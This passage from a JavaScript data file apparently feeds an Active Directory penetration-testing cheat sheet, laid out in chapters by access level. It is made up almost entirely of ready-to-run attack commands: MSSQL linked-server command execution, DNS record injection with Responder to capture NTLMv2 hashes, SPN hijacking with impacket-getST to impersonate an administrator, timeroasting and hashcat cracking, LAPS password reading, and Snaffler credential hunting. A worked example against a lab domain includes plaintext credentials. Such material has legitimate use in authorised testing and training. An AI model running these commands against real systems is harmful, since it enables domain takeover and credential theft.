EXEC sp_configure 'show advanced options', 0;
RECONFIGURE;`
                    },
                    {
                        "description": "Linked servers",
                        "command": `# Run inside an mssqlclient.py session

# 1. List the linked servers (any of these commands)
enum_links;
EXEC sp_linkedservers;
SELECT name FROM sys.servers;

# 2. Note the names of the linked servers (SRV_NAME)
...

# 3. Run a command on linked server SQL07
EXECUTE ('whoami') AT [SQL07]`
                    },
                    {
                        "description": "Linked server - capture its hash via a DNS record",
                        "command": `# Linked server without DNS record? Point its name to you, capture the auth

# 1. Check whether the linked server has a DNS record
adidnsdump {{RHOST}} -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' --outfile dns_records.csv -r

# 2. Create that A record, pointing to your machine
dnstool.py -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' --record '__DNS_A_RECORD_TO_BE_INSERTED__' --action add -t A --data {{LHOST}} {{RHOST}}

# 3. Start responder to capture the authentication
responder -I {{NIC}} -Pv

# 4. In mssqlclient.py, query the linked server (connects to you)
EXEC ('SELECT 1') AT [SQL07]

# 5. Collect the captured NTLMv2 hash from the responder output
...`
                    },
                ]
            },
            {
                title: "SPN Hijacking (findDelegation.py)",
                description: "Move a delegated SPN to the DC and get a ticket for it as Administrator.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "Generic steps",
                        "command": `# Requirements:
# - Write access to the SPNs of the source and target account
# - Constrained delegation to the SPNs you control
# - A privileged user to impersonate (not protected/sensitive)

# Reference: https://www.thehacker.recipes/ad/movement/kerberos/delegations/constrained

# Summary: move SPNs from a low-value host (WEB01$) to a high-value one (DC01$).
# Delegation to those SPNs then gives you
# a service ticket for the DC by impersonating a privileged user.

# 1. Find accounts with constrained delegation and the SPNs they can delegate to
findDelegation.py "{{DOMAIN}}.{{ROOTDNS}}"/"{{USERNAME}}":'{{PASSWORD}}'

# 2. Current SPNs of the source and target accounts
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_1$' -q '{{RHOST}}'
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_2$' -q '{{RHOST}}'

# 3. Remove each delegated SPN from the source (-r)
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_1$' -s 'REMOVE/SPN.{{DOMAIN}}.{{ROOTDNS}}' -r {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_1$' -s 'REMOVE/SPN.{{DOMAIN}}.{{ROOTDNS}}' -r {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}

# 4. Add the SPNs removed in step 3 to machine_account_2$; run once per SPN
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_2$' -s 'ADD/SPN.{{DOMAIN}}.{{ROOTDNS}}' {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_2$' -s 'ADD/SPN.{{DOMAIN}}.{{ROOTDNS}}' {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}

# 5. As the delegating account: ticket for the moved SPN as administrator,
# and rewrite the service name to CIFS on the target host (-altservice)
impacket-getST -spn '<PROTO>/{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' -impersonate "administrator" '{{DOMAIN}}'/'{{USERNAME}}':'{{PASSWORD}}' -altservice 'CIFS/{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' -dc-ip {{RHOST}}`
                    },
                    {
                        "description": "Example scenario (SPN of WEB01 moved to DC01)",
                        "command": `# Example: move HTTP/WEB01 (delegated by a.white_adm) to DC01 -> CIFS on DC01

# 1. Accounts with delegation and their SPNs
findDelegation.py "pirate.htb"/"a.white_adm":'Password@123'

# OUTPUT:
# AccountName\tAccountType\tDelegationType\t\t\t\t\tDelegationRightsTo\t\tSPN
# -----------\t\t-----------\t\t\t----------------------------------\t\t\t\t---------------------\t\t\t----------
# DC01$\t\tComputer\t\tUnconstrained\t\t\t\t\tN/A\t\t\t\t\tYes
# a.white_adm\tPerson\t\t\tConstrained w/ Protocol Transition\thttp/WEB01.pirate.htb\tYes
# a.white_adm\tPerson\t\t\tConstrained w/ Protocol Transition\tHTTP/WEB01\t\t\tYes

# 2. Show the current SPNs of web01$ and dc01$
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'web01$' -q '10.129.17.89'
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'dc01$' -q '10.129.17.89'

# 3. Remove the 'HTTP/WEB01.pirate.htb' and 'HTTP/WEB01' SPNs from web01$
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'web01$' -s 'HTTP/WEB01.pirate.htb' -r dc01.pirate.htb
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'web01$' -s 'HTTP/WEB01' -r dc01.pirate.htb

# 4. Add the 'HTTP/WEB01.pirate.htb' and 'HTTP/WEB01' SPNs to dc01$
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'dc01$' -s 'HTTP/WEB01.pirate.htb' dc01.pirate.htb
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'dc01$' -s 'HTTP/WEB01' dc01.pirate.htb

# 5. Ticket as administrator for the moved SPN, rewritten to CIFS/DC01
impacket-getST -spn 'HTTP/WEB01.pirate.htb' -impersonate "administrator" 'pirate'/'a.white_adm':'Password@123' -altservice 'CIFS/DC01.pirate.htb' -dc-ip 10.129.17.89`
                    },
                ]
            },
            {
                title: "Domain enumeration (adcheck, linwinpwn)",
                description: "Utilize tooling for a complete AD enumeration check.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "adcheck",
                        "command": `# 1. run adcheck, output as HTML
adcheck -d '{{DOMAIN}}.{{ROOTDNS}}' -u '{{USERNAME}}' -p '{{PASSWORD}}' --dc-ip '{{RHOST}}' -o html`
                    },
                    {
                        "description": "linwinpwn",
                        "command": `# 1. Automatic enumeration, authenticated (also hash/ticket)
linWinPwn -t {{RHOST}} -d {{DOMAIN}}.{{ROOTDNS}} -u {{USERNAME}} -p {{PASSWORD}} --auto -o authenticated_linwinpwn_{{DOMAIN}}.txt`
                    },
                ]
            },
        ]
    },
    {
        chapter: "5. AD status: valid credentials (edge cases)",
        checks: [
            {
                title: "timeroasting (nxc)",
                description: "Get computer account hashes via MS-SNTP and crack weak ones offline.",
                code: `# 1. Request NTP responses per computer RID and save the hashes
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M timeroast

# 2. Crack the hashes with hashcat (mode 31300)
hashcat -m 31300 timeroast.txt /usr/share/wordlists/rockyou.txt`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "6. AD status: shell on a domain-joined machine",
        checks: [
            {
                title: "Read LAPS passwords (LAPSToolkit)",
                description: "Who can read LAPS passwords? Read them if you can.",
                code: `# Reference: https://github.com/leoloobeek/LAPSToolkit/blob/master/LAPSToolkit.ps1

# 1. Import LAPSToolkit in PowerShell
. .\\LAPSToolkit.ps1

# 2. List the groups that are delegated to read LAPS passwords (per OU)
Find-LAPSDelegatedGroups

# 3. List the users and groups with the extended right to read LAPS passwords
Find-AdmPwdExtendedRights

# 4. Computers with LAPS (password shown if you may read it)
Get-LAPSComputers`,
                code_language: synt_powershell,
                // command_list: [
                //     {
                //         "description": "",
                //         "command": ``
                //     },
                // ]
            },
            {
                title: "Find sensitive files on shares (Snaffler)",
                description: "Find credentials and sensitive files on all domain shares.",
                code: `# 1. Find interesting files on domain shares (log: snaffler.log)
Snaffler.exe -s -d {{DOMAIN}}.{{ROOTDNS}} -o snaffler.log -v data`,
                code_language: synt_powershell,
            },
        ]
    },
]
